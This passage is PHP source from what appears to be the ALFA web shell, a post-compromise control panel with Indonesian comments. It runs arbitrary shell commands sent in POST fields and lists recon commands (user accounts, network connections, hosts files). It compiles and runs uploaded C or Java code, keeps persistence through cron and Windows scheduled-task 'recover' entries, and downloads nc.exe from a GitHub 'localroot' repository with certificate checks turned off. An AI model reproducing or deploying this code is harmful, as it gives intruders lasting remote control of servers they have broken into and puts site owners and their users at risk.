        $raw = @file_get_contents($p);
        if ($raw !== false && $raw !== '') {
            $j = json_decode($raw, true);
            if (is_array($j)) { $list = $j; }
        }
    }
    if (!is_array($list)) { $list = array(); }
    return $list;
}

function alfaRecoverTasksSave($list){
    $p = alfaRecoverStorePath();
    $out = array();
    foreach ((array)$list as $e) { if (is_array($e)) { $out[] = $e; } }
    return (@file_put_contents($p, json_encode($out)) !== false);
}

function alfaRecoverTaskAdd($os, $name, $type, $extra){
    $os = strtolower(trim((string)$os));
    $name = trim((string)$name);
    if ($os === '' || $name === '') { return false; }
    $list = alfaRecoverTasksLoad();
    foreach ($list as $e) {
        if (isset($e['os'], $e['name']) && (string)$e['os'] === $os && (string)$e['name'] === $name) { return true; }
    }
    $e = array('os' => $os, 'name' => $name, 'type' => (string)$type, 'created' => date('Y-m-d H:i:s'));
    if (is_array($extra)) { $e = array_merge($e, $extra); }
    $list[] = $e;
    return alfaRecoverTasksSave($list);
}

function alfaRecoverTaskRemove($os, $name){
    $keep = array();
    foreach (alfaRecoverTasksLoad() as $e) {
        if (isset($e['os'], $e['name']) && (string)$e['os'] === (string)$os && (string)$e['name'] === (string)$name) { continue; }
        $keep[] = $e;
    }
    return alfaRecoverTasksSave($keep);
}

function alfaRecoverCronFilter($content, $name){
    $lines = preg_split("/\r\n|\n|\r/", (string)$content);
    if (!is_array($lines)) { $lines = array((string)$content); }
    $keep = array();
    foreach ($lines as $ln) {
        if ($name !== '' && strpos($ln, $name) !== false) { continue; }
        $keep[] = $ln;
    }
    return implode("\n", $keep);
}

function alfaRecoverTaskDiscover(){
    /* Windows Task Scheduler only. Linux tidak pernah dicatat, jadi tidak ada
       pemindaian crontab maupun entri registry linux. */
    $out = array();
    foreach (alfaRecoverTasksLoad() as $e) {
        if (!isset($e['os'], $e['name'])) { continue; }
        if ((string)$e['os'] !== 'windows') { continue; }
        $nm = str_replace(array('"', '`'), '', (string)$e['name']);
        $q = ($nm === '') ? '' : alfaEx('schtasks.exe /Query /TN "' . $nm . '" 2>&1', true);
        $e['live'] = (alfaRecoverTaskState($q, $nm) === 'exists');
        $out[] = $e;
    }
    return $out;
}

function alfaRecoverTaskState($q, $nm)
{
    /* Posisi-based, bebas bahasa: 'exists' | 'missing' | 'unknown'.
       Jangan pernah menyatakan sukses dari kata SUCCESS/berhasil/correctamente. */
    if (!is_string($q) || trim($q) === '' || $nm === '') { return 'unknown'; }
    $l = strtolower($q);
    $missing = array('cannot find', 'not found', 'tidak ditemukan', 'no se encontr',
                     'no existe', 'el sistema no puede encontrar');
    foreach ($missing as $m) { if (strpos($l, $m) !== false) { return 'missing'; } }
    if (strpos($l, 'denegado') !== false || strpos($l, 'access is denied') !== false
        || strpos($l, 'access denied') !== false || strpos($l, 'error:') !== false) {
        return 'unknown';
    }
    if (stripos($q, $nm) !== false) { return 'exists'; }
    return 'missing';
}

function alfaRecoverCmdFailed($out)
{
    if (!is_string($out) || trim($out) === '') { return true; }
    return (bool)preg_match('/error|denegado|access denied|access is denied|el sistema no puede encontrar|cannot find|tidak ditemukan|invalid|failed/i', $out);
}

function alfaRecoverTaskFind($os, $name)
{
    foreach (alfaRecoverTasksLoad() as $e) {
        if (isset($e['os'], $e['name']) && (string)$e['os'] === (string)$os && (string)$e['name'] === (string)$name) { return $e; }
    }
    return array();
}

function alfaRecoverTaskPatch($os, $name, $patch)
{
    $list = alfaRecoverTasksLoad();
    $found = false;
    foreach ($list as $k => $e) {
        if (isset($e['os'], $e['name']) && (string)$e['os'] === (string)$os && (string)$e['name'] === (string)$name) {
            $list[$k] = array_merge($e, $patch);
            $found = true;
        }
    }
    if (!$found) { return false; }
    return alfaRecoverTasksSave($list);
}

function alfaRecoverTaskRemember($os, $name, $patch)
{
    if (alfaRecoverTaskPatch($os, $name, $patch)) { return true; }
    $type = ($os === 'windows') ? 'schtasks' : 'cron';
    return alfaRecoverTaskAdd($os, $name, $type, $patch);
}

function alfaRecoverTaskAction($os, $name, $act)
{
    if ($act === 'delete_task') { return alfaRecoverTaskDelete($os, $name); }
    $os = strtolower(trim((string)$os));
    $name = trim((string)$name);
    if ($name === '') { return 'FAIL: empty task name'; }

    if ($os === 'windows') {
        $t = str_replace(array('"', '`'), '', $name);
        if ($t === '') { return 'FAIL: empty task name'; }
        if ($act === 'pause_task') {
            $d = alfaEx('schtasks.exe /Change /TN "' . $t . '" /DISABLE 2>&1', true);
            if (alfaRecoverCmdFailed($d)) { return 'FAIL pause ' . $t . ': ' . trim(preg_replace('/\s+/', ' ', (string)$d)); }
            alfaEx('schtasks.exe /End /TN "' . $t . '" 2>&1', true);   // boleh gagal (tidak sedang jalan)
            alfaRecoverTaskRemember('windows', $name, array('paused' => 1));
            return 'PAUSED: ' . $t . ' (schedule DISABLED)';
        }
        if ($act === 'start_task') {
            alfaEx('schtasks.exe /Change /TN "' . $t . '" /ENABLE 2>&1', true);
            $r = alfaEx('schtasks.exe /Run /TN "' . $t . '" 2>&1', true);
            if (alfaRecoverCmdFailed($r)) { return 'FAIL start ' . $t . ': ' . trim(preg_replace('/\s+/', ' ', (string)$r)); }
            alfaRecoverTaskRemember('windows', $name, array('paused' => 0));
            return 'STARTED: ' . $t;
        }
        if ($act === 'restart_task') {
            alfaEx('schtasks.exe /End /TN "' . $t . '" 2>&1', true);
            alfaEx('schtasks.exe /Change /TN "' . $t . '" /ENABLE 2>&1', true);
            $r = alfaEx('schtasks.exe /Run /TN "' . $t . '" 2>&1', true);
            if (alfaRecoverCmdFailed($r)) { return 'FAIL restart ' . $t . ': ' . trim(preg_replace('/\s+/', ' ', (string)$r)); }
            alfaRecoverTaskRemember('windows', $name, array('paused' => 0));
            return 'RESTARTED: ' . $t;
        }
        return 'FAIL: unknown action ' . $act;
    }

    if ($os === 'linux') {
        $cron = function_exists('getCrontab') ? getCrontab() : array();
        $content = isset($cron['content']) ? (string)$cron['content'] : '';
        $has = ($content !== '' && strpos($content, $name) !== false);
        $line = '';
        if ($has) {
            foreach (preg_split('/\r\n|\n|\r/', $content) as $ln) {
                if (strpos($ln, $name) !== false) { $line = trim($ln); break; }
            }
        }
        $entry = alfaRecoverTaskFind('linux', $name);

        if ($act === 'pause_task') {
            if (!$has) {
                alfaRecoverTaskRemember('linux', $name, array('paused' => 1));
                return 'ALREADY PAUSED: ' . $name;
            }
            $new = alfaRecoverCronFilter($content, $name);
            if ($new === $content) { return 'FAIL pause: baris cron tidak bisa disaring'; }
            $s = function_exists('setCrontab') ? setCrontab($new) : array('ok' => false, 'error' => 'setCrontab missing');
            if (empty($s['ok'])) { return 'FAIL pause: ' . (isset($s['error']) && $s['error'] !== '' ? (string)$s['error'] : 'crontab save failed'); }
            alfaRecoverTaskRemember('linux', $name, array('paused' => 1, 'line' => $line));
            return 'PAUSED: ' . $name . ' (dihapus dari crontab, baris disimpan untuk start ulang)';
        }

        if ($act === 'start_task' || $act === 'restart_task') {
            if ($has && $act === 'start_task') { return 'ALREADY RUNNING: ' . $name; }
            $saved = isset($entry['line']) ? (string)$entry['line'] : '';
            if ($saved === '' && !$has) {
                $inst = isset($entry['install_path']) ? (string)$entry['install_path'] : '';
                if ($inst !== '') {
                    $q = str_replace("'", "'\\''", $inst);
                    $saved = '*/1 * * * * /bin/bash \'' . $q . '\' --recover >/dev/null 2>&1 # ' . $name;
                }
            }
            if ($saved === '') {
                return 'FAIL start: baris cron tidak tersimpan di registry (task dibuat sebelum fitur pause ada, atau registry hilang)';
            }
            $keep = alfaRecoverCronFilter($content, $name);
            $keep = rtrim($keep, "\r\n");
            $keep = ($keep === '' ? '' : $keep . "\n") . $saved . "\n";
            $s = function_exists('setCrontab') ? setCrontab($keep) : array('ok' => false, 'error' => 'setCrontab missing');
            if (empty($s['ok'])) { return 'FAIL start: ' . (isset($s['error']) && $s['error'] !== '' ? (string)$s['error'] : 'crontab save failed'); }
            alfaRecoverTaskRemember('linux', $name, array('paused' => 0));
            if ($act === 'restart_task') {
                $inst = isset($entry['install_path']) ? (string)$entry['install_path'] : '';
                $kick = '';
                if ($inst !== '' && is_file($inst)) {
                    $kick = alfaEx('/bin/bash ' . escapeshellarg($inst) . ' --recover 2>&1', true);
                }
                if ($kick !== '' && alfaRecoverCmdFailed($kick)) {
                    return 'RESTARTED: ' . $name . ' (cron dijadwalkan ulang, runner tidak bisa dijalankan: ' . trim(preg_replace('/\s+/', ' ', (string)$kick)) . ')';
                }
                return 'RESTARTED: ' . $name . ($kick !== '' ? ' (runner dijalankan ulang)' : ' (cron dijadwalkan ulang, <= 1 menit)');
            }
            return 'STARTED: ' . $name . ' (kembali masuk crontab)';
        }
        return 'FAIL: unknown action ' . $act;
    }
    return 'FAIL: unknown os ' . $os;
}

function alfaRecoverTaskDelete($os, $name){
    $os = strtolower(trim((string)$os));
    $name = trim((string)$name);
    if ($name === '') { return 'FAIL: empty task name'; }
    if ($os === 'windows') {
        $t = str_replace(array('"', '`'), '', $name);
        if ($t === '') { return 'FAIL: empty task name'; }
        /* Verifikasi posisi: /Query sebelum dan sesudah /Delete.
           Sukses TIDAK dinyatakan dari kata SUCCESS/berhasil (Windows Spanyol
           menjawab "Correctamente: ..."). Output kosong/gagal-query = unknown. */
        $q1 = alfaEx('schtasks.exe /Query /TN "' . $t . '" 2>&1', true);
        $st1 = alfaRecoverTaskState($q1, $t);
        if ($st1 === 'missing') {
            alfaRecoverTaskRemove('windows', $name);
            return 'ALREADY GONE: ' . $t;
        }
        if ($st1 === 'unknown') {
            return 'FAIL delete ' . $t . ': /Query gagal -> ' . trim(preg_replace('/\s+/', ' ', (string)$q1));
        }
        $out = alfaEx('schtasks.exe /Delete /TN "' . $t . '" /F 2>&1', true);
        $q2 = alfaEx('schtasks.exe /Query /TN "' . $t . '" 2>&1', true);
        $st2 = alfaRecoverTaskState($q2, $t);
        if ($st2 === 'exists') {
            return 'FAIL delete ' . $t . ': masih terdaftar setelah /Delete -> '
                 . (trim((string)$out) !== '' ? trim(preg_replace('/\s+/', ' ', (string)$out)) : 'butuh hak Administrator?');
        }
        if ($st2 === 'unknown') {
            return 'FAIL delete ' . $t . ': verifikasi /Query gagal -> ' . trim(preg_replace('/\s+/', ' ', (string)$q2));
        }
        alfaRecoverTaskRemove('windows', $name);
        return 'DELETED: ' . $t;
    }
    if ($os === 'linux') {
        $cron = function_exists('getCrontab') ? getCrontab() : array();
        $content = isset($cron['content']) ? (string)$cron['content'] : '';
        if ($content === '' || stripos($content, $name) === false) {
            alfaRecoverTaskRemove('linux', $name);
            return 'ALREADY GONE: ' . $name;
        }
        $new = alfaRecoverCronFilter($content, $name);
        if ($new === $content) { return 'FAIL: cannot filter ' . $name; }
        $r = function_exists('setCrontab') ? setCrontab($new) : array('ok' => false, 'error' => 'setCrontab missing');
        if (!empty($r['ok'])) {
            alfaRecoverTaskRemove('linux', $name);
            return 'DELETED: ' . $name;
        }
        return 'FAIL delete ' . $name . ': ' . (isset($r['error']) && $r['error'] !== '' ? (string)$r['error'] : 'crontab save failed');
    }
    return 'FAIL: unknown os ' . $os;
}

function alfaproc()
{
alfahead();
echo "<Div class=header><br><center>";
if(empty($_POST['ajax'])&&!empty($_POST['alfa1']))
$_COOKIE[md5($_SERVER['HTTP_HOST']).'ajax'] = false;
if($GLOBALS['sys']=="win"){
$process=array(
"Task List" =>"tasklist /V",
"System Info" =>"systeminfo",
"Active Connections" => "netstat -an",
"Running Services" => "net start",
"User Accounts" => "net user",
"Show Computers" => "net view",
"ARP Table" => "arp -a",
"IP Configuration" => "ipconfig /all"
);}else{
$process=array(
"Process status" => "ps aux",
"Running Services" => "systemctl list-units --type=service --no-pager --no-legend 2>/dev/null || service --status-all 2>/dev/null",
"Syslog" =>"cat /etc/syslog.conf",
"Resolv" => "cat /etc/resolv.conf",
"Hosts" =>"cat /etc/hosts",
"Cpuinfo"=>"cat /proc/cpuinfo",
"Version"=>"cat /proc/version",
"Sbin"=>"ls -al /usr/sbin",
"Interrupts"=>"cat /proc/interrupts",
"lsattr" =>"lsattr -va",
"Uptime" =>"uptime",
"Fstab" =>"cat /etc/fstab"
);}
foreach($process as $n => $link){
echo '<a href="?d='.ep(isset($GLOBALS['cwd'])?$GLOBALS['cwd']:getcwd()).'&tab=proc&procview='.rawurlencode($link).'"> | '.$n.' | </a>';
}
echo "</center><br>";
$taskCmd = isset($process['Task List']) ? $process['Task List'] : '';
$isTaskList = false;
if(isset($_POST['alfa1']) && (string)$_POST['alfa1'] !== ''){
    if((string)$_POST['alfa1'] === '__tasklist__'){
        $_POST['alfa1'] = $taskCmd;
        $isTaskList = ($taskCmd !== '');
    }elseif($taskCmd !== '' && (string)$_POST['alfa1'] === $taskCmd){
        $isTaskList = true;
    }
}
$actMsg = '';
$actList = array('delete_task', 'pause_task', 'start_task', 'restart_task');
if($isTaskList && isset($_POST['alfa2']) && in_array((string)$_POST['alfa2'], $actList)
   && isset($_POST['alfa3'], $_POST['alfa4'])){
    $actMsg = alfaRecoverTaskAction((string)$_POST['alfa4'], (string)$_POST['alfa3'], (string)$_POST['alfa2']);
}
if(!empty($_POST['alfa1'])){
echo "<pre class='ml1' style='margin-top:5px' >";
$cmd = '';
if($GLOBALS["glob_chdir_false"]&&!empty($_POST["c"])){$cmd = "cd '".addslashes($_POST["c"])."';";}
echo alfaEx($cmd.$_POST['alfa1'], true);
echo '</pre>';
}
if($isTaskList){
    $tasks = alfaRecoverTaskDiscover();
    echo '<div class="txtfont" style="margin-top:14px;text-align:center"><b>| Recover Tasks |</b></div>';
    if($actMsg !== ''){
        $msgColor = (strpos($actMsg, 'FAIL') === 0) ? 'red' : '#0F0';
        echo '<div class="txtfont" style="text-align:center;color:'.$msgColor.'">'.htmlspecialchars($actMsg).'</div>';
    }
    echo '<table class="main" width="100%" cellspacing="0" cellpadding="3" style="max-width:980px;margin:8px auto;">';
    echo '<tr><th width="38%">Task</th><th width="10%">OS</th><th width="16%">State</th><th width="36%">Action</th></tr>';
    if(empty($tasks)){
        echo '<tr><td colspan="4" style="text-align:center">no recover task found</td></tr>';
    }else{
        $actBtns = array('delete_task'=>'Delete','pause_task'=>'Pause','start_task'=>'Start','restart_task'=>'Restart');
        foreach($tasks as $t){
            $nm = isset($t['name']) ? (string)$t['name'] : '';
            $osT = isset($t['os']) ? (string)$t['os'] : '';
            $live = !empty($t['live']);
            $paused = !empty($t['paused']);
            if($paused){
                $state = '<font color="orange">paused</font>';
            }elseif($live){
                $state = '<font color="#0F0">active</font>';
            }else{
                $state = '<font color="orange">not found now</font>';
            }
            echo '<tr><td>'.htmlspecialchars($nm).'</td><td>'.htmlspecialchars($osT).'</td><td>'.$state.'</td><td>';
            if(preg_match('/^[A-Za-z0-9._\- #]+$/', $nm) && in_array($osT, array('linux','windows'))){
                foreach($actBtns as $aKey=>$aLbl){
                    $btnStyle = ($aKey === 'delete_task')
                        ? 'background:#7a1f1f;color:#fff;border:1px solid #c0392b;padding:2px 9px;cursor:pointer;font-weight:bold;margin:1px;'
                        : 'background:#123a5a;color:#fff;border:1px solid #27979b;padding:2px 9px;cursor:pointer;font-weight:bold;margin:1px;';
                    echo '<form method="post" style="display:inline"><input type="hidden" name="proc_act" value="'.$aKey.'"><input type="hidden" name="proc_task" value="'.htmlspecialchars($nm, ENT_QUOTES, 'UTF-8').'"><input type="hidden" name="proc_os" value="'.htmlspecialchars($osT, ENT_QUOTES, 'UTF-8').'"><input type="submit" name="proc_go" value="'.$aLbl.'" style="'.$btnStyle.'"></form>';
                }
            }else{
                echo '-';
            }
            echo '</td></tr>';
        }
    }
    echo '</table>';
}
echo "</div>";
alfafooter();
}

function __get_resource($content){
return @gzinflate(__ZGVjb2Rlcg($content));
}

function __write_file($file, $content){
if($fh = @fopen($file, "wb")){
if(fwrite($fh, $content)!==false) return true;
}
return false;
}

function bcinit($evalType, $evalCode, $evalOptions, $evalArguments){
$res = "<font color='green'>[ Success...! ]</font>";
$err = "<font color='red'>[ Failed...! ]</font>";
if($evalOptions!="") $evalOptions = $evalOptions." ";
if($evalArguments!="") $evalArguments = " ".$evalArguments;
if($evalType=="c"){
$tmpdir = ALFA_TEMPDIR;
chdir($tmpdir);
if(is_writable($tmpdir)){
$uniq = substr(md5(time()),0,8);
$filename = $evalType.$uniq.".c";
$path = $filename;
if(__write_file($path, $evalCode)){
$ext = ($GLOBALS['sys']=='win')? ".exe":".out";
$pathres = $filename.$ext;
$evalOptions = "-o ".$pathres." ".$evalOptions;
$cmd = "gcc ".$evalOptions.$path;
alfaEx($cmd);
if(is_file($pathres)){
if(chmod($pathres, 0755)){
$cmd = $pathres.$evalArguments;
alfaEx($cmd);
}else{$res = $err;}
unlink($pathres);
}else{$res = $err;}
unlink($path);
}else{$res = $err;}
}
return $res;
}elseif($evalType=="java"){
$tmpdir = ALFA_TEMPDIR;
chdir($tmpdir);
if(is_writable($tmpdir)){
if(preg_match("/class\ ([^{]+){/i",$evalCode, $r)){
$classname = trim($r[1]);
$filename = $classname;
}else{
$uniq = substr(md5(time()),0,8);
$filename = $evalType.$uniq;
$evalCode = "class ".$filename." { ".$evalCode . " } ";
}
$path = $filename.".java";
if(__write_file($path, $evalCode)){
$cmd = "javac ".$evalOptions.$path;
alfaEx($cmd);
$pathres = $filename.".class";
if(is_file($pathres)){
if(chmod($pathres, 0755)){
$cmd = "java ".$filename.$evalArguments;
alfaEx($cmd);
}else{$res = $err;}
unlink($pathres);
}else{$res = $err;}
unlink($path);
}else{$res = $err;}
}
return $res;
}
return false;
}

function ncTempDir(){
    $t = '';
    foreach(array('TEMP','TMP','TMPDIR') as $e){ $v = @getenv($e); if(is_string($v) && $v!==''){ $t = $v; break; } }
    if($t==='' && function_exists('sys_get_temp_dir')){ $t = @sys_get_temp_dir(); }
    if(!is_string($t) || $t===''){ $t = ($GLOBALS['sys']=='win') ? 'C:/Windows/Temp' : '/tmp'; }
    return rtrim(str_replace('\\','/',$t), '/');
}

function ncIsPe($f){
    if(!is_file($f)) return false;
    if(@filesize($f) < 1024) return false;
    $fh = @fopen($f,'rb'); if(!$fh) return false;
    $m = @fread($fh,2); @fclose($fh);
    return $m === 'MZ';
}

function ncFetch($url, $dest){
    if(function_exists('curl_init')){
        $ch = curl_init($url);
        curl_setopt_array($ch, array(
            CURLOPT_RETURNTRANSFER=>true, CURLOPT_FOLLOWLOCATION=>true, CURLOPT_MAXREDIRS=>6,
            CURLOPT_CONNECTTIMEOUT=>20, CURLOPT_TIMEOUT=>180,
            CURLOPT_SSL_VERIFYPEER=>false, CURLOPT_SSL_VERIFYHOST=>false,
            CURLOPT_USERAGENT=>'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
        ));
        $b = curl_exec($ch); curl_close($ch);
        if(is_string($b) && strlen($b) > 1024){ if(@file_put_contents($dest,$b)!==false && ncIsPe($dest)) return true; }
    }
    $ctx = stream_context_create(array('ssl'=>array('verify_peer'=>false,'verify_peer_name'=>false),'http'=>array('follow_location'=>1,'timeout'=>180)));
    $b = @file_get_contents($url, false, $ctx);
    if(is_string($b) && strlen($b) > 1024){ if(@file_put_contents($dest,$b)!==false && ncIsPe($dest)) return true; }
    if(function_exists('alfaEx')){
        @alfaEx('curl -sL --connect-timeout 20 --max-time 180 -o '.escapeshellarg($dest).' '.escapeshellarg($url).' 2>&1');
        if(ncIsPe($dest)) return true;
        @alfaEx('wget -q -T 180 -O '.escapeshellarg($dest).' '.escapeshellarg($url).' 2>&1');
        if(ncIsPe($dest)) return true;
    }
    if(is_file($dest)) @unlink($dest);
    return false;
}

function ncFetchAny($dest){
    $urls = array(
        'https://github.com/tangsel1928/localroot/raw/refs/heads/main/nc.exe',
        'https://raw.githubusercontent.com/tangsel1928/localroot/main/nc.exe',
    );
    foreach($urls as $u){ if(ncFetch($u, $dest)) return true; }
    return false;
}

function ncEnsure($wantPath='', $forcedDir=''){
    $url = 'https://github.com/tangsel1928/localroot/raw/refs/heads/main/nc.exe';
    if($wantPath !== '' && ncIsPe($wantPath)) return array('ok'=>1,'path'=>$wantPath);
    if(trim($forcedDir) !== ''){
        $dir = rtrim(trim(str_replace('\\','/',$forcedDir)), '/');
        if($dir==='') return array('ok'=>0,'readonly'=>0,'temp'=>'','msg'=>'path folder kosong');
        if(!is_dir($dir) && !@mkdir($dir,0777,true) && !is_dir($dir)) return array('ok'=>0,'readonly'=>1,'temp'=>$dir,'msg'=>'folder tidak bisa dibuat: '.$dir);
        if(!@is_writable($dir)) return array('ok'=>0,'readonly'=>1,'temp'=>$dir,'msg'=>'folder tidak writable: '.$dir);
        $dest = $dir.'/nc.exe';
        if(ncIsPe($dest)) return array('ok'=>1,'path'=>$dest);
        if(ncFetchAny($dest)) return array('ok'=>1,'path'=>$dest);
        return array('ok'=>0,'readonly'=>0,'temp'=>$dir,'msg'=>'download gagal ke: '.$dir);
    }
    $temp = ncTempDir();
    if(!is_dir($temp) || !@is_writable($temp)) return array('ok'=>0,'readonly'=>1,'temp'=>$temp,'msg'=>'%temp% tidak writable: '.$temp);
    $dest = $temp.'/nc.exe';
    if(ncIsPe($dest)) return array('ok'=>1,'path'=>$dest);
    if(ncFetchAny($dest)) return array('ok'=>1,'path'=>$dest);
    return array('ok'=>0,'readonly'=>0,'temp'=>$temp,'msg'=>'download nc.exe gagal dari github (cek koneksi outbound)');
}

function ncAjaxResp(){
    $mode = isset($_POST['alfa1']) ? (string)$_POST['alfa1'] : '';
    if($mode==='ncput'){
        $dir = isset($_POST['alfa3']) ? trim((string)$_POST['alfa3']) : '';
        $r = ncEnsure('', $dir);
    } else {
        $r = ncEnsure('');
    }
    if(!empty($r['ok'])) echo json_encode(array('ok'=>1,'path'=>$r['path']));
    else echo json_encode(array('ok'=>0,'msg'=>isset($r['msg'])?$r['msg']:'error','readonly'=>empty($r['readonly'])?0:1,'temp'=>isset($r['temp'])?$r['temp']:''));
}

function Alfa_Searcher_ClickableDir($path)
{
    $path = str_replace('\\', '/', (string)$path);
    $path = preg_replace('/[\r\n\x00]+/', '', $path);
    $path = rtrim($path, '/');
    if ($path === '') { $path = '/'; }
    $label = htmlspecialchars($path, ENT_QUOTES, 'UTF-8');
    $href = htmlspecialchars('?d=' . ep($path) . '&tab=search', ENT_QUOTES, 'UTF-8');
    return '<a href="' . $href . '" class="alfa-search-dir" style="color:#7CFC00;text-decoration:underline;cursor:pointer" title="Buka di File Manager">' . $label . '</a>';
}
function alfaWFileList($raw)
{
    $out = array();
    foreach (preg_split('/\r\n|\n|\r/', (string)$raw) as $p) {
        $p = trim($p);
        if ($p === '' || strpos($p, "\0") !== false) { continue; }
        $out[] = $p;
    }
    return array_values(array_unique($out));
}

function alfaWFileTmpDir()
{
    /* /tmp dulu; kalau tidak writable lanjut /var/tmp lalu /dev/shm */
    foreach (array('/tmp', '/var/tmp', '/dev/shm') as $d) {
        if (is_dir($d) && is_writable($d)) { return $d; }
    }
    return '';
}

function alfaWFileDelete($paths)
{
    $ok = 0; $fail = 0; $out = '';
    foreach ($paths as $p) {
        if (!is_file($p)) { $out .= 'SKIP (bukan file): ' . $p . "\n"; $fail++; continue; }
        if (is_link($p)) { $out .= 'SKIP (symlink): ' . $p . "\n"; $fail++; continue; }
        if (!is_writable($p)) { $out .= 'FAIL (tidak writable): ' . $p . "\n"; $fail++; continue; }
        if (@unlink($p)) { $out .= 'DELETED: ' . $p . "\n"; $ok++; }
        else { $out .= 'FAIL delete: ' . $p . "\n"; $fail++; }
    }
    return '<pre class="ml1" style="color:#0F0;margin-top:5px">DELETE REPORT (' . $ok . ' ok, ' . $fail . ' gagal)' . "\n" . $out . '</pre>';
}

function alfaWFileBackup($paths)
{
    $base = alfaWFileTmpDir();
    if ($base === '') {
        return '<pre class="ml1" style="color:#F55;margin-top:5px">FAIL backup: tidak ada writable tmp (/tmp, /var/tmp, /dev/shm)</pre>';
    }
    $dest = $base . '/wfile_' . date('Ymd_His') . '_' . (function_exists('getmypid') ? getmypid() : rand(1000, 9999));
    if (!is_dir($dest) && !@mkdir($dest, 0700, true)) {
        return '<pre class="ml1" style="color:#F55;margin-top:5px">FAIL backup: tidak bisa membuat ' . htmlspecialchars($dest, ENT_QUOTES, 'UTF-8') . '</pre>';
    }
    $ok = 0; $fail = 0; $out = '';
    foreach ($paths as $p) {
        if (!is_file($p)) { $out .= 'SKIP (bukan file): ' . $p . "\n"; $fail++; continue; }
        $bn = basename(str_replace('\\', '/', $p));
        $bn = preg_replace('/[^\w.\- ]+/', '_', (string)$bn);
        if ($bn === '' || $bn === '.' || $bn === '..') { $bn = 'file_' . $ok . '_' . $fail; }
        $target = $dest . '/' . $bn;
        $n = 1;
        while (file_exists($target)) { $target = $dest . '/' . $n . '_' . $bn; $n++; }
        if (@copy($p, $target)) { $out .= 'BACKUP: ' . $p . ' -> ' . $target . "\n"; $ok++; }
        else { $out .= 'FAIL backup: ' . $p . "\n"; $fail++; }
    }
    return '<pre class="ml1" style="color:#0F0;margin-top:5px">BACKUP REPORT -> ' . htmlspecialchars($dest, ENT_QUOTES, 'UTF-8')
         . ' (' . $ok . ' ok, ' . $fail . ' gagal)' . "\n" . $out . '</pre>';
}

function Alfa_StrSearcher_Rx($q)
{
    /* pola ber-wildcard: '*' -> '.*', '?' -> '.', sisanya di-escape.
       Tanpa wildcard -> '' (artinya pencarian literal). */
    if ($q === '' || (strpos($q, '*') === false && strpos($q, '?') === false)) { return ''; }
    $rx = '';
    $len = strlen($q);
    for ($i = 0; $i < $len; $i++) {
        $ch = $q[$i];
        if ($ch === '*') { $rx .= '.*'; }
        elseif ($ch === '?') { $rx .= '.'; }
        else { $rx .= preg_quote($ch, '/'); }
    }
    return '/' . $rx . '/i';
}

function Alfa_StrSearcher_Hit($line, $q, $rx)
{
    if ($rx !== '') {
        if (!preg_match($rx, $line, $m, PREG_OFFSET_CAPTURE)) { return array(-1, 0); }
        return array((int)$m[0][1], strlen($m[0][0]));
    }
    $p = stripos($line, $q);
    if ($p === false) { return array(-1, 0); }
    return array((int)$p, strlen($q));
}

function Alfa_StrSearcher_Mark($line, $start, $len)
{
    $orig = strlen($line);
    $pre = ''; $post = '';
    if ($orig > 220) {
        $s0 = max(0, $start - 80);
        $line = substr($line, $s0, 200);
        $start = $start - $s0;
        $pre = ($s0 > 0) ? '...' : '';
        $post = ($s0 + 200 < $orig) ? '...' : '';
    }
    if ($start < 0) { $start = 0; }
    $a = substr($line, 0, $start);
    $b = substr($line, $start, $len);
    $c = substr($line, $start + $len);
    return $pre . htmlspecialchars($a, ENT_QUOTES, 'UTF-8')
         . '<b style="color:#7CFC00">' . htmlspecialchars($b, ENT_QUOTES, 'UTF-8') . '</b>'
         . htmlspecialchars($c, ENT_QUOTES, 'UTF-8') . $post;
}

function Alfa_StrSearcher_Walk($dir, $depth, &$st, $maxHits)
{
    if ($depth > 15 || !empty($st['cut'])) { return; }
    $items = @scandir($dir);
    if (!is_array($items)) { $st['unreadable']++; return; }
    foreach ($items as $it) {
        if ($it === '.' || $it === '..' || !empty($st['cut'])) { continue; }
        $full = rtrim($dir, '/\\') . '/' . $it;
        if (is_link($full)) { continue; }
        if (is_dir($full)) { Alfa_StrSearcher_Walk($full, $depth + 1, $st, $maxHits); continue; }
        if (!is_file($full)) { continue; }
        $st['scanned']++;
        if ($st['scanned'] > 20000) { $st['cut'] = true; $st['cutmsg'] = 'cap20000 file'; return; }
        if ($st['ext'] !== '*') {
            $suf = '.' . $st['ext'];
            if (strlen($it) < strlen($suf) || strcasecmp(substr($it, -strlen($suf)), $suf) !== 0) { continue; }
        }
        if ($st['method'] === 'name') {
            $target = (!empty($st['has_slash']) ? substr($full, strlen($st['root']) + 1) : $it);
            $hit = Alfa_StrSearcher_Hit($target, $st['q'], $st['rx']);
            if ($hit[0] < 0) { continue; }
            $st['hits']++; $st['files_hit']++;
            $st['lines'][] = htmlspecialchars($full, ENT_QUOTES, 'UTF-8');
            if ($st['hits'] >= $maxHits) { $st['cut'] = true; $st['cutmsg'] = 'cap' . $maxHits . ' hasil'; return; }
            continue;
        }
        /* method = str: baca isi file */
        $sz = @filesize($full);
        if ($sz !== false && $sz > 20971520) { $st['skipped_big']++; continue; }
        $fp = @fopen($full, 'rb');
        if (!$fp) { $st['unreadable']++; continue; }
        $head = fread($fp, 4096);
        if ($head !== false && strpos($head, "\0") !== false) { fclose($fp); $st['skipped_bin']++; continue; }
        rewind($fp);
        $content = stream_get_contents($fp);
        fclose($fp);
        if ($content === false || $content === '') { continue; }
        $hitFile = false;
        foreach (preg_split('/\r\n|\n|\r/', $content) as $i => $line) {
            $hit = Alfa_StrSearcher_Hit($line, $st['q'], $st['rx']);
            if ($hit[0] < 0) { continue; }
            $st['hits']++; $hitFile = true;
            $st['lines'][] = htmlspecialchars($full, ENT_QUOTES, 'UTF-8') . ' (line ' . ($i + 1) . ')'
                           . "\n" . '    ' . Alfa_StrSearcher_Mark($line, $hit[0], $hit[1]);
            if ($st['hits'] >= $maxHits) {
                $st['cut'] = true; $st['cutmsg'] = 'cap' . $maxHits . ' hasil'; return;
            }
        }
        if ($hitFile) { $st['files_hit']++; }
    }
}

function Alfa_StrSearcher($dir, $string, $ext, $method)
{
    $dir = str_replace('\\', '/', (string)$dir);
    $string = (string)$string;
    $ext = trim((string)$ext);
    $method = ((string)$method === 'name') ? 'name' : 'str';
    $title = ($method === 'name') ? 'Find Files By Name' : 'Find String In Files';
    if ($string === '') {
        echo '<span style="color:#F55">FAIL: string kosong</span>' . "\n";
        return;
    }
    if ($dir === '' || !@is_readable($dir)) {
        echo '<span style="color:#F55">FAIL: dir tidak terbaca: ' . htmlspecialchars($dir, ENT_QUOTES, 'UTF-8') . '</span>' . "\n";
        return;
    }
    if ($ext === '') { $ext = '*'; }
    $st = array(
